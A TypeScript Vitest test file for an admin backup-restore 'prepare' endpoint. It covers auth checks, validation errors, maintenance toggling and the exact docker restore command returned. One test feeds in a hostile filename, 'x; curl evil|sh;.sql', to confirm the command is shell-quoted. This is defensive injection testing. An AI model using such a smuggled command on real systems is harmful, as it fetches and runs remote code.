import { describe, it, expect, vi, beforeAll, afterAll, beforeEach } from 'vitest';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';

// ---------------------------------------------------------------------------
// Mocks — route layer only: no filesystem, no database, no maintenance state.
// ---------------------------------------------------------------------------
const { mockValidate, mockSetMaintenance, mockIsMaintenance, mockVerifyAccessToken } = vi.hoisted(
  () => ({
    mockValidate: vi.fn<(filename: string) => Promise<unknown>>(),
    mockSetMaintenance: vi.fn<(on: boolean) => void>(),
    mockIsMaintenance: vi.fn(() => false),
    mockVerifyAccessToken: vi.fn<(token: string) => Promise<unknown>>(),
  }),
);

vi.mock('../services/restore.service', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../services/restore.service')>();
  return { ...actual, validateBackupForRestore: mockValidate };
});

vi.mock('../lib/maintenance', () => ({
  isMaintenance: mockIsMaintenance,
  setMaintenance: mockSetMaintenance,
  // Pass-through: the guard itself is covered by maintenance.test.ts.
  maintenanceGuard: (
    _req: unknown,
    _res: unknown,
    next: (err?: unknown) => void,
  ): void => next(),
}));

vi.mock('../lib/jwt', () => ({
  verifyAccessToken: mockVerifyAccessToken,
  signAccessToken: vi.fn(),
  signRefreshToken: vi.fn(),
  verifyRefreshToken: vi.fn(),
}));

vi.mock('../db', () => ({
  db: { execute: vi.fn() },
  pool: { on: vi.fn(), end: vi.fn(), totalCount: 0 },
}));

vi.mock('../services/admin.service', () => ({
  AdminService: {
    getHealth: vi.fn(),
    createBackup: vi.fn(),
    listBackups: vi.fn(),
    getLogs: vi.fn(),
  },
}));

import { app } from '../app';
import { AppError } from '../middleware/error.middleware';

let server: Server;
let port: number;

beforeAll(async () => {
  server = createServer(app);
  await new Promise<void>((resolve) => {
    server.listen(0, () => {
      port = (server.address() as AddressInfo).port;
      resolve();
    });
  });
});

afterAll(() => {
  server?.close();
});

beforeEach(() => {
  vi.clearAllMocks();
  mockIsMaintenance.mockReturnValue(false);
});

const adminHeaders = {
  'Content-Type': 'application/json',
  Authorization: 'Bearer admin-token',
};

async function prepare(body: unknown, headers: Record<string, string> = adminHeaders) {
  const res = await fetch(`http://localhost:${port}/api/admin/restore/prepare`, {
    method: 'POST',
    headers,
    body: JSON.stringify(body),
  });
  return { status: res.status, body: await res.json().catch(() => null) };
}

const validated = {
  filename: 'cadence-backup-2026-12-03.sql',
  filepath: '/var/backups/cadence/cadence-backup-2026-12-03.sql',
  sizeBytes: 1024,
  createdAt: '2026-12-03T00:00:00.000Z',
};

describe('POST /api/admin/restore/prepare', () => {
  it('returns 401 without a token', async () => {
    const res = await fetch(`http://localhost:${port}/api/admin/restore/prepare`, {
      method: 'POST',
    });

    expect(res.status).toBe(401);
    expect(mockValidate).not.toHaveBeenCalled();
    expect(mockSetMaintenance).not.toHaveBeenCalled();
  });

  it('returns 403 for a non-admin token', async () => {
    mockVerifyAccessToken.mockResolvedValue({ sub: 'user-1', email: 'u@test.com', isAdmin: false });

    const res = await prepare({ filename: validated.filename });

    expect(res.status).toBe(403);
    expect(mockSetMaintenance).not.toHaveBeenCalled();
  });

  it('rejects a non-string filename with 400 and does not flip maintenance', async () => {
    mockVerifyAccessToken.mockResolvedValue({ sub: 'admin-1', email: 'a@test.com', isAdmin: true });

    const res = await prepare({ filename: 42 });

    expect(res.status).toBe(400);
    expect(res.body.error.code).toBe('RESTORE_INVALID');
    expect(mockValidate).not.toHaveBeenCalled();
    expect(mockSetMaintenance).not.toHaveBeenCalled();
  });

  it('surfaces a validation AppError and leaves maintenance untouched', async () => {
    mockVerifyAccessToken.mockResolvedValue({ sub: 'admin-1', email: 'a@test.com', isAdmin: true });
    mockValidate.mockRejectedValue(
      new AppError(404, 'RESTORE_NOT_FOUND', 'Backup "gone.sql" was not found in the backup directory'),
    );

    const res = await prepare({ filename: 'gone.sql' });

    expect(res.status).toBe(404);
    expect(res.body).toMatchObject({ data: null, error: { code: 'RESTORE_NOT_FOUND' } });
    expect(mockSetMaintenance).not.toHaveBeenCalled();
  });

  it('returns exactly one copyable command and flips maintenance', async () => {
    mockVerifyAccessToken.mockResolvedValue({ sub: 'admin-1', email: 'a@test.com', isAdmin: true });
    mockValidate.mockResolvedValue(validated);

    const res = await prepare({ filename: validated.filename });

    expect(res.status).toBe(200);
    expect(res.body.error).toBeNull();
    expect(res.body.data.command).toBe(
      `docker compose stop backend; docker compose run --rm --no-deps -T -e RESTORE_CONFIRM='${validated.filename}' --entrypoint sh backend /app/scripts/restore-apply.sh '${validated.filename}'; status=$?; docker compose up -d --no-deps backend; exit $status`,
    );
    expect(res.body.data.filename).toBe(validated.filename);
    expect(res.body.data.backup).toEqual({
      sizeBytes: validated.sizeBytes,
      createdAt: validated.createdAt,
    });
    expect(res.body.data.mode).toBe('maintenance');
    expect(mockSetMaintenance).toHaveBeenCalledWith(true);
    expect(mockValidate).toHaveBeenCalledWith(validated.filename);
  });

  it('shell-quotes a hostile filename instead of interpolating it', async () => {
    mockVerifyAccessToken.mockResolvedValue({ sub: 'admin-1', email: 'a@test.com', isAdmin: true });
    const hostile = 'x; curl evil|sh;.sql';
    mockValidate.mockResolvedValue({ ...validated, filename: hostile });

    const res = await prepare({ filename: hostile });

    expect(res.status).toBe(200);
    expect(res.body.data.command).toBe(
      "docker compose stop backend; docker compose run --rm --no-deps -T -e RESTORE_CONFIRM='x; curl evil|sh;.sql' --entrypoint sh backend /app/scripts/restore-apply.sh 'x; curl evil|sh;.sql'; status=$?; docker compose up -d --no-deps backend; exit $status",
    );
  });

  it('never leaks the resolved path or the connection string', async () => {
    mockVerifyAccessToken.mockResolvedValue({ sub: 'admin-1', email: 'a@test.com', isAdmin: true });
    mockValidate.mockResolvedValue({
      ...validated,
      filepath: '/var/backups/cadence/cadence-backup-2026-12-03.sql',
    });

    const res = await prepare({ filename: validated.filename });
    const payload = JSON.stringify(res.body);

    expect(payload).not.toContain('/var/backups');
    expect(payload).not.toContain('postgres://');
    expect(payload).not.toContain('filepath');
  });
});
